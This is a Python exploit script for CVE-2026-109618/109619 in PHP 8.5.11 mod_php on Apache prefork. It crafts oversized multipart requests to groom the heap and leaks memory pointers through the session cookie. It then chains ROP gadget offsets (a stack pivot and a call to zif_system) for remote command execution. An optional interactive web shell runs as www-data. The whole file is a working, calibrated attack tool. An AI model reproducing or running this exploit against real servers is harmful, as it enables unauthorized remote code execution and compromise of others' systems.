#!/usr/bin/env python3
"""
Header Amplification Exploit & Calibration Harness for CVE-2026-109618 / 109619
Target: PHP 8.5.11 NTS mod_php Apache prefork (Debian Bookworm)
Target Host: HOST-IP:8386 /raw.php
"""
import argparse
import os
import re
import socket
import ssl
import struct
import sys
import time
import urllib.parse

# ---- Default calibrated constants (Header Amplification) ----
DEFAULT_HOST = "HOST-IP"
DEFAULT_PORT = 8386
DEFAULT_PATH = "/raw.php"

A_S = 64            # bin-128 drain fields
A_N = 427458        # duplicate header lines in the file part header block
A_NLEN = 8          # file-part name length
A_FLEN = 8          # file-part filename length
A_LIVE64 = 63       # live bin-64 seeds
B_PRE = 7           # 3968-byte pre fields
B_PRE_LEN = 3968
B_PLANT_LEN = 8065  # 2-page zend_string body
B_PLANT_OFF = 0x1f68
B_FORGE_GC = 0x0000000600000002   # rc=2, IS_STRING
B_FORGE_LEN = 0x1000
B_WALK = 230000     # "X: a" lines in last part
ID_PAGE = 125
ID_OFF = 0xF80

ABND = b"S" * 17
BBND = b"B" * 17

# Common ASLR candidate deltas (libphp_base - main_chunk) from profiling
DEFAULT_CANDIDATE_DELTAS = [
    0x1c00000,   # Current Debian Bookworm Apache prefork (+28MB)
    -0x3800000,  # Debian Bookworm baseline (-56MB)
    0x3400000,   # Alternative alignment mmap (+52MB)
    -0x1a00000,  # Legacy profile (-26MB)
]


def _pad(prefix: str, i: int, n: int) -> str:
    s = "%s%04d" % (prefix, i)
    return (s + "x" * n)[:n]


def wrap_command(cmd: str, proof_path: str = "/var/www/html/proof.txt") -> str:
    cmd = cmd.strip()
    if ">" in cmd:
        final_cmd = cmd
    else:
        final_cmd = f"{cmd}>{proof_path}"
    if len(final_cmd) > 47:
        print(f"[!] WARNING: Command '{final_cmd}' is {len(final_cmd)} bytes (carrier limit: 47 chars)!")
        print("    Commands > 47 bytes will corrupt adjacent memory or truncate at null byte.")
    return final_cmd


def _post(host: str, port: int, path: str, body: bytes, boundary: bytes,
          read_cap: int, timeout: float, extra_headers: bytes = b"",
          use_ssl: bool = False, custom_host: str | None = None) -> bytes:
    host_hdr = custom_host or (host if (port == 80 or port == 443) else f"{host}:{port}")
    req = (("POST %s HTTP/1.1\r\nHost: %s\r\n" %
            (path, host_hdr)).encode() + extra_headers +
           ("Content-Type: multipart/form-data; boundary=%s\r\n"
            "Content-Length: %d\r\nConnection: close\r\n\r\n" %
            (boundary.decode(), len(body))).encode())
    s = socket.create_connection((host, port), timeout=timeout)
    if use_ssl or port == 443:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=custom_host or host)
    s.settimeout(timeout)
    out = bytearray()
    try:
        s.sendall(req + body)
        while len(out) < read_cap:
            c = s.recv(65536)
            if not c:
                break
            out += c
    except (socket.timeout, OSError):
        pass
    finally:
        s.close()
    return bytes(out)


def build_a(s: int = A_S, n: int = A_N, nlen: int = A_NLEN, flen: int = A_FLEN,
            live64: int = A_LIVE64, fn: str = "f") -> bytes:
    parts = []
    for i in range(s):
        parts.append((_pad("g", i, 103), None, b"v" * 8, b""))
    for i in range(live64):
        parts.append(("L%04d" % i, None, b"K" * 39, b""))
    parts.append(("PHPSESSID", None, b"\x00", b""))
    parts.append(("PHP_SESSION_UPLOAD_PROGRESS", None, b"pwn", b""))
    fill = (b"X: a\r\n") * n
    fname = ("A" * (flen - 4) + ".txt").encode()
    cd = (b'Content-Disposition: form-data; name="' + fn.encode() +
          b'"; filename="' + fname + b'"\r\n'
          b"Content-Type: application/octet-stream\r\n")
    parts.append((fn, fname.decode(), b"A" * 64, cd + fill))
    o = bytearray()
    for name, filename, data, extra in parts:
        o += b"--" + ABND + b"\r\n"
        if extra:
            o += extra
        elif filename is not None:
            o += (b'Content-Disposition: form-data; name="' + name.encode() +
                  b'"; filename="' + filename.encode() + b'"\r\n'
                  b'Content-Type: application/octet-stream\r\n')
        else:
            o += b'Content-Disposition: form-data; name="' + name.encode() + b'"\r\n'
        o += b"\r\n" + data + b"\r\n"
    o += b"--" + ABND + b"--\r\n"
    return bytes(o)


def build_b(pre: int = B_PRE, pre_len: int = B_PRE_LEN,
            plant_len: int = B_PLANT_LEN, plant_off: int = B_PLANT_OFF,
            forge_gc: int = B_FORGE_GC, forge_len: int = B_FORGE_LEN,
            walk: int = B_WALK, sid: bytes = b"attacksessionid0001") -> bytes:
    parts = []
    for i in range(pre):
        tag = b"P%03d" % (i % 1000)
        parts.append(("P%04d" % i, (tag + b"Q" * pre_len)[:pre_len], None))
    body = bytearray((b"GP" + b"G" * plant_len)[:plant_len])
    struct.pack_into("<Q", body, plant_off + 0, forge_gc)
    struct.pack_into("<Q", body, plant_off + 8, 0)
    struct.pack_into("<Q", body, plant_off + 16, forge_len)
    parts.append(("GP", bytes(body), None))
    parts.append(("PHPSESSID", sid, None))
    parts.append(("PHP_SESSION_UPLOAD_PROGRESS", b"pwn", None))
    hdr = (b'Content-Disposition: form-data; name="w1"\r\n' +
           b"X: a\r\n" * walk + b"\r\n")
    parts.append(("w1", b"1", hdr))
    o = bytearray()
    for name, data, hb in parts:
        o += b"--" + BBND + b"\r\n"
        if hb is not None:
            o += hb
        else:
            o += b'Content-Disposition: form-data; name="' + name.encode() + b'"\r\n'
        o += b"\r\n" + data + b"\r\n"
    o += b"--" + BBND + b"--\r\n"
    return bytes(o)


def build_b_min() -> bytes:
    parts = [("PHPSESSID", b"attacksessionid0001"),
             ("PHP_SESSION_UPLOAD_PROGRESS", b"pwn"),
             ("w1", b"1")]
    o = bytearray()
    for name, data in parts:
        o += b"--" + BBND + b"\r\n"
        o += b'Content-Disposition: form-data; name="' + name.encode() + b'"\r\n\r\n'
        o += data + b"\r\n"
    o += b"--" + BBND + b"--\r\n"
    return bytes(o)


def decode_pointers(cookie: bytes) -> tuple[list[int], int]:
    dec = urllib.parse.unquote_to_bytes(cookie.decode("latin1", errors="ignore"))
    ptrs = []
    for off in range(0, len(dec) - 7, 8):
        v = struct.unpack_from("<Q", dec, off)[0]
        if 0x7F0000000000 <= v < 0x800000000000:
            ptrs.append(v)
    if not ptrs:
        return [], 0
    bases = {}
    for v in ptrs:
        b = v & ~0x1FFFFF
        bases[b] = bases.get(b, 0) + 1
    base = max(bases.items(), key=lambda kv: kv[1])[0]
    return ptrs, base


def inspect_pointers(ptrs: list[int]) -> dict:
    groups = {}
    for p in ptrs:
        b = p & ~0x1FFFFF
        if b not in groups:
            groups[b] = []
        groups[b].append(p)
    return groups


def parse_response_info(resp: bytes) -> dict:
    info = {"len": len(resp), "status": 0, "first_line": "", "fatal": "", "cookie": b""}
    if not resp:
        return info
    head, _, body = resp.partition(b"\r\n\r\n")
    lines = head.split(b"\r\n")
    if lines:
        info["first_line"] = lines[0].decode("latin1", errors="ignore")
        m = re.match(r"^HTTP/\S+\s+(\d+)", info["first_line"])
        if m:
            info["status"] = int(m.group(1))
    m = re.search(rb"Set-Cookie:\s*PHPSESSID=([^\r\n;]*)", head, re.IGNORECASE)
    if m:
        info["cookie"] = m.group(1)
    m = re.search(rb"Fatal error:\s*([^\r\n<]+)", body)
    if m:
        info["fatal"] = m.group(1).decode("latin1", errors="ignore")
    return info


class ChainRunner:
    def __init__(self, host: str, port: int, path: str, timeout: float = 60.0,
                 use_ssl: bool = False, custom_host: str | None = None):
        self.host = host
        self.port = port
        self.path = path
        self.timeout = timeout
        self.use_ssl = use_ssl
        self.custom_host = custom_host

    def send_a(self, **kw) -> bytes:
        body = build_a(**kw)
        return _post(self.host, self.port, self.path, body, ABND, read_cap=1 << 20,
                     timeout=max(120.0, self.timeout), use_ssl=self.use_ssl, custom_host=self.custom_host)

    def send_b(self, **kw) -> bytes:
        body = build_b(**kw)
        return _post(self.host, self.port, self.path, body, BBND, read_cap=1 << 20,
                     timeout=max(240.0, self.timeout), use_ssl=self.use_ssl, custom_host=self.custom_host)

    def rotate(self) -> None:
        # Crash prefork child via stale ps_files
        self.send_a()
        time.sleep(0.2)
        _post(self.host, self.port, self.path, build_b_min(), BBND, read_cap=1 << 16,
              timeout=20.0, use_ssl=self.use_ssl, custom_host=self.custom_host)
        time.sleep(0.35)


def main():
    ap = argparse.ArgumentParser(description="Header Amplification Runner & Automated 1-Click RCE")
    ap.add_argument("--host", default=DEFAULT_HOST, help="Target host (IP or domain)")
    ap.add_argument("--port", type=int, default=DEFAULT_PORT, help="Target port")
    ap.add_argument("--path", default=DEFAULT_PATH, help="PHP script path")
    ap.add_argument("--ssl", action="store_true", help="Enable HTTPS / TLS")
    ap.add_argument("--domain", default=None, help="Custom Host header / SNI")
    ap.add_argument("--a-n", type=int, default=A_N)
    ap.add_argument("--walk", type=int, default=B_WALK)
    ap.add_argument("--pre", type=int, default=B_PRE)
    ap.add_argument("--mode", choices=["full", "a_only", "b_only", "rotate"], default="full")
    ap.add_argument("--rce", action="store_true", help="Trigger Phase 3 RCE immediately upon leak")
    ap.add_argument("--shell", action="store_true", help="Spawn interactive web shell upon successful RCE")
    ap.add_argument("--cmd", default="id>/var/www/html/proof.txt", help="RCE command")
    ap.add_argument("--proof-url", default="/proof.txt", help="Proof URL")
    ap.add_argument("--delta", type=lambda x: int(x, 0), default=None,
                    help="Single delta: libphp_base = main_chunk + delta (e.g. 0x1c00000)")
    ap.add_argument("--deltas", default=None,
                    help="Comma-separated candidate deltas to brute-force (e.g. 0x1c00000,-0x3800000)")
    ap.add_argument("--retries", type=int, default=3, help="Max retry attempts for Phase 2 leak (default: 3)")
    ap.add_argument("--timeout", type=float, default=60.0)
    args = ap.parse_args()

    use_ssl = args.ssl or args.port == 443
    runner = ChainRunner(args.host, args.port, args.path, timeout=args.timeout,
                         use_ssl=use_ssl, custom_host=args.domain)

    if args.mode == "rotate":
        print(f"[*] Rotating worker on {args.host}:{args.port}...")
        runner.rotate()
        print("[+] Done rotate.")
        return

    if args.mode == "a_only":
        print(f"[*] Sending A request with n={args.a_n}...")
        start = time.monotonic()
        resp = runner.send_a(n=args.a_n)
        elapsed = time.monotonic() - start
        info = parse_response_info(resp)
        print(f"[*] A: resp_len={info['len']} status={info['status']} first_line='{info['first_line']}' elapsed={elapsed:.2f}s fatal='{info['fatal']}' cookie_len={len(info['cookie'])}")
        return

    if args.mode == "full":
        base = None
        for attempt in range(1, args.retries + 1):
            if args.retries > 1:
                print(f"[*] Step 1: Rotating worker to get fresh heap (attempt {attempt}/{args.retries})...")
            else:
                print(f"[*] Step 1: Rotating worker to get fresh heap...")
            runner.rotate()
            print(f"[*] Step 2: Sending A request (n={args.a_n})...")
            start = time.monotonic()
            resp_a = runner.send_a(n=args.a_n)
            elapsed_a = time.monotonic() - start
            info_a = parse_response_info(resp_a)
            print(f"[*] A: resp_len={info_a['len']} status={info_a['status']} first_line='{info_a['first_line']}' elapsed={elapsed_a:.2f}s fatal='{info_a['fatal']}' cookie_len={len(info_a['cookie'])}")

            time.sleep(0.2)
            print(f"[*] Step 3: Sending B request (walk={args.walk}, pre={args.pre})...")
            start = time.monotonic()
            resp_b = runner.send_b(walk=args.walk, pre=args.pre)
            elapsed_b = time.monotonic() - start
            info_b = parse_response_info(resp_b)
            cookie = info_b["cookie"]
            ptrs, base = decode_pointers(cookie)
            groups = inspect_pointers(ptrs)
            print(f"[*] B: resp_len={info_b['len']} status={info_b['status']} first_line='{info_b['first_line']}' elapsed={elapsed_b:.2f}s cookie_len={len(cookie)} pointers={len(ptrs)} chunk_base={hex(base) if base else 0}")
            for b, plist in groups.items():
                print(f"    Base candidate: {hex(b)} ({len(plist)} ptrs), e.g. {hex(plist[0])}")
            if base:
                break
            if attempt < args.retries:
                print(f"[-] Base recovery failed on attempt {attempt}. Retrying with fresh worker rotate in 1.0s...")
                time.sleep(1.0)

        if not base:
            print("[-] No candidate recovered base after retries. Exiting.")
            return

        print(f"[+] SUCCESS! Recovered chunk_base = {hex(base)}")

        # Determine Candidate Deltas
        if args.deltas:
            candidate_deltas = [int(x.strip(), 0) for x in args.deltas.split(",")]
        elif args.delta is not None:
            candidate_deltas = [args.delta]
        else:
            candidate_deltas = DEFAULT_CANDIDATE_DELTAS

        if args.rce or args.shell:
            print(f"[*] Phase 3: RCE Sink & Delta Verification...")
            print(f"[*] Candidate deltas to evaluate: {[hex(d) for d in candidate_deltas]}")
            working_delta = None
            working_libphp = None

            from rce import execute_rce

            for idx, delta in enumerate(candidate_deltas, 1):
                libphp_base = base + delta
                print(f"\n[+] [{idx}/{len(candidate_deltas)}] Testing delta {hex(delta)} -> libphp_base = {hex(libphp_base)}")
                print(f"[*] Step 4: Rotating worker to get virgin heap for Phase 3 RCE sink...")
                runner.rotate()
                time.sleep(0.5)

                cmd_to_run = wrap_command(args.cmd)
                print(f"[*] Triggering Phase 3 RCE with command: {cmd_to_run!r}")
                res = execute_rce(
                    host=args.host,
                    port=args.port,
                    path=args.path,
                    heap_base=base,
                    libphp_base=libphp_base,
                    command=cmd_to_run,
                    proof_url=args.proof_url,
                    block_offset=0x5a400,
                    rce_headers=402500,
                    pivot_offset=0x64904e,
                    pop_rdi_offset=0x197128,
                    pop_rsi_offset=0x195a89,
                    ret_offset=0x183016,
                    zif_system_offset=0x5996e0,
                    use_ssl=use_ssl,
                    custom_host=args.domain,
                )
                if res:
                    working_delta = delta
                    working_libphp = libphp_base
                    print(f"\n[+++] RCE EXECUTION VERIFIED SUCCESSFULLY with delta {hex(delta)}!")
                    break
                else:
                    print(f"[-] Delta {hex(delta)} failed. Worker crashed as expected. Trying next candidate...")

            if not working_delta:
                print("\n[-] All candidate deltas failed. Exploit did not achieve verified RCE.")
                return

            if args.shell:
                print("\n" + "=" * 65)
                print("[*] SPAWNING INTERACTIVE WEB SHELL (www-data)")
                print(f"[*] Locked parameters: chunk_base={hex(base)}, libphp_base={hex(working_libphp)} (delta={hex(working_delta)})")
                print("[*] Max payload length: 24 chars (e.g. 'whoami', 'uname -a', 'ls /')")
                print("[*] Type 'exit' or 'quit' to terminate.")
                print("=" * 65 + "\n")
                while True:
                    try:
                        user_cmd = input("web-shell (www-data) $ ").strip()
                    except (EOFError, KeyboardInterrupt):
                        print("\n[*] Exiting web shell.")
                        break
                    if not user_cmd:
                        continue
                    if user_cmd.lower() in ("exit", "quit"):
                        print("[*] Exiting web shell.")
                        break

                    cmd_exec = wrap_command(user_cmd)
                    runner.rotate()
                    time.sleep(0.3)
                    execute_rce(
                        host=args.host,
                        port=args.port,
                        path=args.path,
                        heap_base=base,
                        libphp_base=working_libphp,
                        command=cmd_exec,
                        proof_url=args.proof_url,
                        block_offset=0x5a400,
                        rce_headers=402500,
                        pivot_offset=0x64904e,
                        pop_rdi_offset=0x197128,
                        pop_rsi_offset=0x195a89,
                        ret_offset=0x183016,
                        zif_system_offset=0x5996e0,
                        use_ssl=use_ssl,
                        custom_host=args.domain,
                    )
        else:
            # Just print the first candidate or default
            libphp_base = base + candidate_deltas[0]
            print(f"[+] Default libphp_base = {hex(libphp_base)} (main_chunk + {hex(candidate_deltas[0])})")
            print("[*] Hint: Pass --rce to trigger Phase 3 RCE, or --shell for interactive shell.")


if __name__ == "__main__":
    main()
